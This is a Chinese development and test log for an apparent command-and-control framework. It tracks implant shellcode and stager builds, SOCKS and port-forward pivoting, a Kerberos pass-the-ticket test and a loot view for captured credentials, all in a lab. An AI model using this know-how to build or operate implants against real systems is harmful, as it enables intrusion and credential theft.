*Last updated: 2026-11-16 — 第十三轮：§2 剩余 4 条实测转 PASS、§4 跳板口径重判。2.5 x64 Shellcode 产物 102,246 B、头 `56 48 89 e6…`、sha256 `b632cd96…6996d`；2.6 x86 Shellcode 97,126 B、头 `56 89 e6 83 e4 f0…`、sha256 `9cc4d1e6…bf2a3`；2.10 `arm64` 报 `unsupported architecture`、2.11 `bogus` 报 `unsupported format`，均不产文件。SOCKS 中继端到端实测：`agent_task`（DemonID `0x37917891`，CommandID `2540`）`socks add Params=1080` → `ok:true task_id:SOCKS2`，`Get-NetTCPConnection` 见 `127.0.0.1:1080 Listen OwningProcess=4076`；握手 `0500` + CONNECT 回包 `050000010a0a0a3d0016`（10.10.10.61:22），收到 `SSH-2.0-OpenSSH_10.0p2 Debian-7+deb13u4`；`socks kill Params=1080` → `task_id:SOCKS3`，复查端口 CLOSED；`socks add Params=not-a-port` → `AGENT_TASK_FAILED: invalid SOCKS5 port`。入口：`app/src/core/dispatch/agents.rs:538`、`core/src/agent_tasks/agents.rs:92`、`core/src/sockets/mod.rs:98`。另发现 v2 具备 `rportfwd` 命令面（`core/src/agent_tasks/command_enc/payload.rs:258`，参数 `bind_ip;bind_port;forward_ip;forward_port`；phantom 实现在 `agent/phantom/src/command/network.rs:130`，Teamserver / Local 两模式），但无 UI 入口。靶机为验证 4.28 安装了 `wine64`（`wine-10.0`，Debian 10.0~repack-6），`/usr/bin/wine` 不存在，仅 `/usr/lib/wine/wine64`。汇总 116 条：101 PASS / 0 FAIL / 0 PARTIAL / 3 BLOCKED / 3 SKIP / 9 N/A。*
*Last updated: 2026-11-16 — 第十四轮（中继 UI 落地）：会话抽屉新增第 5 个入口「中继 / 端口转发」，`SocketRelayDialog` 提供 SOCKS5 与 rportfwd 两页签，仅 `active` 会话可点；新增 `master/src/lib/socketsApi.ts`（8 个 Tauri command 封装 + `parsePort` / `isIpv4` / `normalizeAgentId` / 任务载荷构造）与 5 个组件（`SocketRelayDialog` / `SocksRelayPanel` / `RportfwdPanel` / `RelayListShell` / `useRelayController`）；`index.css` 追加 40 行 `.relay-*` 样式。前端单测 `node --experimental-strip-types --test src/lib/socketsApi.test.ts` **9 passed**，`tsc --noEmit` OK，`vite build` 204 modules OK。后端 `smartlink-core` sockets **66 passed**（补 `agent_port_fwds` / `agent_socks_servers` 结构化视图与 5 条用例，修正 `add_socks_server` 回显解析），`master` **57 passed**，`cargo fmt --check` OK，`cargo clippy -p smartlink-core -p master --all-targets` 对本轮文件 0 告警（`commands/sockets.rs` 测试改用 `expect`）。汇总口径不变：116 条 / 101 PASS / 3 BLOCKED（4.28/4.29 跳板拓扑、4.31 无域控）。
*Last updated: 2026-11-16 — 第十五轮（运行日志页落地）：新增 `master/src-tauri/src/commands/logs.rs`（`logs_list` / `logs_tail`，文件名白名单 + 字节偏移增量读取 + `reset` 回卷信号）与 `master/src/pages/Logs.tsx` / `pages/logs/{LogStream.tsx,logsView.ts}` / `lib/logsApi.ts`；侧栏第 7 项「运行日志」→ `/logs`。CDP 实测 debug PID 6076：7 项侧栏、文件下拉、2 s 增量追加（追加 ERROR 后 3.5 s 内出现）、级别页签、搜索与空态、暂停/恢复、清屏、63 行上滚后「跳到最新」回底（scrollTop 0→1854）。测试计划 3.11 / 5.4 转 PASS，汇总 116 条 → 103 PASS / 7 N/A / 3 SKIP / 3 BLOCKED / 0 FAIL。质量门：master 60 passed、core 2007 passed、前端 8 passed、tsc OK、vite 208 modules、release 26,651,648 B。*
*Last updated: 2026-11-16 — 第十六轮（事件流页落地）：新增 `master/src/lib/eventFeed.ts`（300 行，`agent:event` 形状识别 / 摘要 / 级别 / 5000 条缓冲 / 4000 字符 detail 截断）与 9 条单测（9 passed）；页面拆 `pages/Events.tsx`（250 行）、`pages/events/EventTable.tsx`（124 行）、`pages/events/eventView.ts`（57 行，5 页签 / 500 行可见上限 / 24px 跟随阈值）；侧栏第 8 项「事件流」、`ROUTE_BY_KEY.events="/events"`、`index.css` 追加 94 行 `.events-*` 样式与 760px 断点。核心修复：`app/src/core/dispatch/listeners.rs` 新增 `broadcast_listener`，create / update / delete / control 四路把 `listener_event_for_action` / `listener_removed_event` 推上 `core.bus`，事件流页才能看到真实生命周期；窄屏 `overflow: visible` 卡片化规则收窄到 `.sessions .table-wrap` / `.session-table*`，否则事件表无法贴底滚动。CDP 实测：`#/events` 容器 `overflowY=auto`、8/18/22 行三次追加均自动贴底（`st=75.2/max=75`、`st=219.2/max=219`）、手动上滚出现「跳到最新」并回底、`ListenerNew` / `ListenerMark` / `ListenerRemove` 三类行与 detail 展开收起、暂停→恢复一次并入均通过；自动跟随与跳转均走 `requestAnimationFrame` 等布局稳定。质量门：`tsc --noEmit` exit 0、`vite build` 212 modules、`node --experimental-strip-types --test src/lib/eventFeed.test.ts` 9 passed、`cargo test -p smartlink-app --lib -- --test-threads=1` 97 passed、`cargo check` OK、`cargo fmt --all -- --check` OK。测试计划 5.1 / 5.2 由 N/A 转 PASS，汇总 116 条 → 105 PASS / 5 N/A / 3 SKIP / 3 BLOCKED / 0 FAIL。*


*Last updated: 2026-11-16 — 第十七轮（Staged / Raw Shellcode 入口）：`cli_format_to_havoc` 由 3 档扩到 5 档（`exe/dll/bin/staged/raw`，含 `staged-shellcode` / `raw-shellcode` 完整写法别名，错误文案同步为 `expected exe, dll, bin, staged, or raw`）；`PayloadFormat` 加 `staged` / `raw`；`PayloadBuildDialog` 五档按钮（`.proto-group.is-five` 三列两行）、Rust agent 仅 EXE、x86 下 RAW 禁用并在切档时自动回退 EXE；`Payloads` 页签加 STAGED / RAW、计数按 `FORMAT_KEYS` 归并、下载兜底扩展名 staged→exe / raw→bin。修复 `payloads/templates/MainStager.c` 真实缺陷：`s_host` / `s_uri` 与 `winsock.h` 的 BSD 兼容宏重名（`s_host` 展开为 `S_un.S_un_b.s_b2`），编译报 `expected '=' ... before '.' token`，改名 `g_stager_host` / `g_stager_uri` 并加注释后 x64 / x86 均通过。实测：staged x64 20,992 B `demon.x64.exe`、raw x64 104,789 B `demon.x64.bin`、raw x86 拒绝（4 类任务 0 残留文件）、staged x86 18,432 B `demon.x86.exe`；UI 7 页签计数 3 / STAGED 2 / RAW 1，弹窗格式区 5 按钮 3 列无溢出，Specter 下 4 档禁用且 `title` 说明原因。质量门：`cargo clippy` 本轮文件 0 告警、`cargo fmt --all --check` OK、`cargo check` OK、`smartlink-app` 97 passed、`tsc --noEmit` OK、`vite build` OK、前端 `payloadActions` 9 passed。§2 由 13 条扩到 14 条，汇总 116 → **117 条 / 109 PASS / 0 SKIP / 5 N/A / 3 BLOCKED / 0 FAIL**。*
*Last updated: 2026-11-16 — 第十八轮（Loot / 抓取结果页落地）：侧栏第 9 项「抓取结果」→ `#/loot`，新增 `master/src/pages/Loot.tsx`（193）/ `pages/loot/lootView.ts`（98）/ `LootTable.tsx`（87）/ `LootDrawer.tsx`（221）/ `decode.ts`（89 + 9 单测）/ `lib/lootApi.ts`（300，含 10 单测）。服务端只认 `kind` / `agentId` / `limit` / `offset`，名称过滤是本页前端行为（`filterLootByName`），空页自动回最后一页；预览三路：图片 blob（`createObjectURL` + `revokeObjectURL`）、文本 4096 B、hex 512 B。CDP 实测 14 行（截图 6 / 下载 6 / 凭据 2）、页签与脚注一致、每页 select 20→50→20 均 14 行、Agent 过滤 2 行 / 名称过滤 1 行、抽屉 id 37 图片 1280×800、id 35 文本 `debian`、id 31 hex 32 行、Esc 与遮罩关闭、另存 7 B sha256 与源一致且同名生成 `(1)`。质量门：`tsc --noEmit` 0、`vite build` 218 modules、前端 19 passed（10 + 9）、`cargo fmt --check` OK、`cargo clippy` 0 新告警、裸 `cargo check` OK、`smartlink-app` 97 passed、`cargo build -p master --features custom-protocol` → 49,498,112 B。汇总维持 117 条 / 109 PASS / 0 SKIP / 5 N/A / 3 BLOCKED / 0 FAIL。*
*Last updated: 2026-11-16 — 第十九轮（A1–A6 收口 + v2-p8 出库）：A1 上传拒空白载荷（`commands/files.rs` +39/-2）；A2 Loot 批量选择/删除/另存/CSV（`app/src/core/dispatch/loot_ops.rs` 178、`core/src/database/loot_ops.rs` 255、`commands/loot_ops.rs` 189、`lib/lootActions.ts` 97、`pages/loot/*` 297）；A3 作业中心页（`commands/jobs.rs` 156、`lib/jobsApi.ts` 168 + 128 测试、`pages/Jobs.tsx` 281）；A5 系统信息页（`commands/server.rs` `server_paths`、`lib/systemInfoApi.ts` 67 + 79 测试、`pages/SystemInfo.tsx` 123、`logging/file_writer.rs` 暴露日志目录）；A6 Specter 会话失效自动重注册（`agent/specter/src/agent/session_recovery.rs` 127、`edge/.../tests_stale_session.rs` 98，3 单测；specter 696 passed / edge 167 passed；`specter.exe` 4,917,248 B）。A6 根因链：Specter ECDH 失败不清 session → master 重启后旧 `connection_id` 查不到 → 服务端 `classify.rs` 返回 `NotEcdh` → Demon 解析器把 ECDH 密文当包体报 `expected <大数> bytes, got 0`；legacy 另有 5 次上限后进程退出。Phantom 同类问题（`run_loop.rs::init_handshake_with_retry`）遗留待单开。E2E 复跑 `run_095635_025e7def`：单测 **476 OK**，场景 30/31/32/33 **4 passed / 0 failed**（31 Specter 3.6 s、32 Phantom 4.3 s、33 netem 7.9 s / 建连中位 18→219 ms）。汇总维持 117 条 / 109 PASS / 0 SKIP / 5 N/A / 3 BLOCKED / 0 FAIL。*
*Last updated: 2026-11-16 — 第二十轮（Phantom 会话恢复 + P8 后验收）：新增 `agent/phantom/src/agent/session_recovery.rs`（107 行；`SESSION_FAILURE_STREAK_LIMIT=3`、退避 400 ms→8 s、注册无限重试只认 kill date）、`agent/phantom/src/agent/tests/registration.rs`（163 行 / 7 用例，必须真实时钟——`start_paused` 会把 reqwest 超时直接判死导致注册空转）；`run_loop.rs` 386→169 行，删 `init_handshake_with_retry` 三次上限，主循环按 `failure_streak` 触发重注册；`transport.rs` 加 10 s `CALLBACK_REQUEST_TIMEOUT`，修 master 停机 + TCP 半开时心跳永久挂起。靶机 `cargo test -p phantom --lib` **293 passed**，release `phantom` 4,398,336 B（18:54）。E2E `run_105548_f42dc238` 场景 30–34 **5 passed**（34 重注册 6.8 s；先等 `session appears dead` 再重启，历史失败根因是停机窗口 <1 s、Phantom 一次未失败）。P8 后验收：`SmartLink.exe` 24.68 MB，冷启动 19200 / 50199 均 0.717 s，停进程 2 s 后监听归零。§3 新增 3.13，汇总 117→**118 条 / 110 PASS**，0 SKIP / 5 N/A / 0 PARTIAL / 3 BLOCKED / 0 FAIL。*

*Last updated: 2026-11-17 — 口径同步（第二十四轮）：4.28 / 4.29 的阻塞原因由「SOCKS 监听硬绑 `127.0.0.1`、跳板机不可达」改为「缺跳板机拓扑」。依据：`core/src/sockets/mod.rs` 的 `add_socks_server_on` 已支持显式绑定地址（`add_socks_server` 仍默认回环，`socks add` 的 `Params` 可写 `<绑定地址>:<端口>`），UI 中继面板已有「监听地址」输入框（`b888a48`，计划书 §11.14 / §11.17）。条数与结论不变：118 条 / 110 PASS / 0 SKIP / 5 N/A / 0 PARTIAL / 3 BLOCKED / 0 FAIL；4.28 / 4.29 仍须真实跳板链 E2E 才能转 PASS，4.31 仍为无域控 BLOCKED。*

*Last updated: 2026-11-17 — 第二十六轮（4.6 真机复测闭环）：本机即 4.12 记录的 Specter 靶机（DESKTOP-L27QVES，中文 Windows 11 build 26300），不必另找中文机器。链路：`cargo build`（debug，14:03）→ `SmartLink.exe --profile profiles/autotest.yaotl`（19200 / 50199 监听，WebView2 CDP 9333）→ `specter.exe --callback-url http://127.0.0.1:19200 --sleep-delay-ms 1000 --sleep-jitter 0`（agent `5aaebaa9` 落库 active=1）→ 造 `C:\smartlink-gbk-test\中文.txt`（21 字节）→ UI invoke `agent_exec`（`cmd /c chcp 936 >nul & dir C:\smartlink-gbk-test`，wait=true）。回显 `中文.txt` 显示正常，`Received Output [301 bytes]`、exit_code 0；对照 `chcp` 回 `活动代码页: 936`、`dir /b` 回 `中文.txt`。P9 的 OEM 代码页容错解码真机通过，4.6 去掉「待复测」尾巴。条数与结论不变：118 条 / 110 PASS / 0 SKIP / 5 N/A / 0 PARTIAL / 3 BLOCKED / 0 FAIL。测试目录 `C:\smartlink-gbk-test` 因本机删除策略限制未清理，留作复现样本。*

*Last updated: 2026-11-17 — 第二十七轮（4.28 / 4.29 跳板链 E2E 转 PASS）：拓扑 = 本机 Demon.exe → WinHTTP named proxy `10.10.10.61:18180`（python3 CONNECT 转发）→ listener `10.10.10.9:19300`（`Hosts=["10.10.10.9"]`，Profile `LegacyMode=true`）。构建 job `BAEE4FCE`（Demon x64 / exe / listener `default`）产出 100,195 B，下载件 sha256 `e8485d2b0b4ce8ec32605b76e48169ad640b846bc7843ad148fe6b5fec8c6999`，与 `target/payload-cache/f04b371ce103c4d98668b0a1f9fada5ab67fefb9183a74de50ba4022f703f40b.exe` 内容一致。`netstat` 双向对照：客户端 `10.10.10.9:58060 → 10.10.10.61:18180 ESTABLISHED`，服务端 `10.10.10.9:19300 ← 10.10.10.61:35386 ESTABLISHED`，服务端只看到跳板地址，证明链路确实经过代理。`ts_agents` 新增 `1614861898`（`0x6040D64A` / DESKTOP-L27QVES / default / active=1）；`agent_exec` 的 `whoami` 回 `desktop-l27qves\administrator`（task `832842BC`）。条数与结论：118 条 / 112 PASS / 0 SKIP / 5 N/A / 0 PARTIAL / 1 BLOCKED（仅 4.31 无域控）/ 0 FAIL。*

*Last updated: 2026-11-17 — 第二十八轮（4.31 Kerberos PTT 本机实测转 PASS）：靶机 `10.10.10.61` 建 Debian 13 + Samba AD DC `dc1.smart.lab`（realm `SMART.LAB`），`kinit Administrator` 后导出 `.tools/administrator.kirbi`（1507 B，sha256 `770455E798A1F91B1BB32266C88C101297D1453758F47FCFF4EB79AD09742CA9`）。`kerberos -ptt`（DemonID `B1F4DAC7` / CommandID `2550` / Luid `0xa69d5`）经 `agent:event` 回 `{"Message":"Successfully imported the Kerberos ticket","Type":"Good","response_type":"Good"}`（task `E7C50FAB`）；同 agent `kerberos -klist`（task `6921C511`）10 个会话全 `Cached tickets: 0`，原生 `klist -li 0xa69d5`（task `01876275`，经 `agent_exec`，DB 有行）报 1314 / `0xC0000061`（客户端没有所需的特权）。以 SYSTEM 计划任务复核 `klist -li 0xa69d5`（`chcp 65001`）看到 `Current LogonId 0:0x3e7` / `Targeted LogonId 0:0xa69d5` / `Cached Tickets: (1)` / `Client: Administrator @ SMART.LAB` / `Server: krbtgt/SMART.LAB @ SMART.LAB` / `KerbTicket Encryption Type: AES-256-CTS-HMAC-SHA1-96` / `Ticket Flags 0x81c20000` / `Start 2026-11-17 15:53:43` / `End 2026-11-18 1:53:43` / `Renew 2026-11-18 15:53:43` / `Cache Flags: 0x1 -> PRIMARY`，票据确已进目标会话，PTT 真成功；探针任务 `SmartLinkKlistProbe` 已删。新增 P26（agent 侧 klist 受 SeTcbPrivilege 限制恒 0，非代码缺陷）/ P27（`core/src/dispatch/kerberos.rs` 回执只 broadcast 不落 `ts_agent_responses`，且文件无 `tracing` 日志；修复属行为变更，待确认）。条数与结论：118 条 / 113 PASS / 0 SKIP / 5 N/A / 0 PARTIAL / 0 BLOCKED / 0 FAIL。*

*Last updated: 2026-11-18 — 第三十轮（剪切板 2610）：§8 追加 8.11–8.13 三条待手工验收（读 / 写 / 无 DISPLAY 平台边界），汇总口径暂不计入待测项，实测后再并表。*。注：三页收敛后抓取结果页不再单列「截图」页签，该记录仍可在「文件下载」档按 kind 前缀检索到库内原始行

*Last updated: 2026-11-20 — 三页收敛（抓取结果 / 事件流 / 作业中心）：① 抓取结果只留「文件下载 / 凭据」两档，`LootTabKey` 收窄为 `"download" | "credential"`、默认 `download`、空态文案改为「Agent 回传的下载文件与凭据会按抓取时间列在这里。」；不设「全部」的原因：服务端 `kind` 是子串匹配，单个值表达不了并集，空串会把历史 screenshot 记录带出来（`KNOWN_KINDS` 仍保留 `screenshot` 仅用于徽章配色）。② 事件流并入运行日志：新建 `master/src/pages/logs/LogPanel.tsx`（300 非空行）、`master/src/pages/logs/EventPanel.tsx`（244 非空行），`master/src/pages/Logs.tsx` 改为 48 行薄壳（两页签，默认「运行日志」），删除 `master/src/pages/Events.tsx`；`pages/events/*` 与 `pages/logs/*` 子目录保留给两个面板复用。③ 作业中心整页删除：`pages/Jobs.tsx`、`lib/jobsApi.ts`、`lib/jobsApi.test.ts`、`src-tauri/src/commands/jobs.rs` 四个文件删除，`commands/mod.rs`、`lib.rs` invoke 注册、`Sidebar.tsx`、`App.tsx` 路由、`index.css` `.jobs-*` 全段、`automatic-test/ui-smoke/ui-smoke-cdp.mjs` NAV（12→9 项）同步清理；core `job.list` / `job.show` 能力保留，AI 工具仍可用。质量门：`tsc --noEmit` 0 错误、`vite build` 成功、前端单测 327 passed / 0 failed、裸 `cargo check` OK、`cargo fmt --all -- --check` OK。*
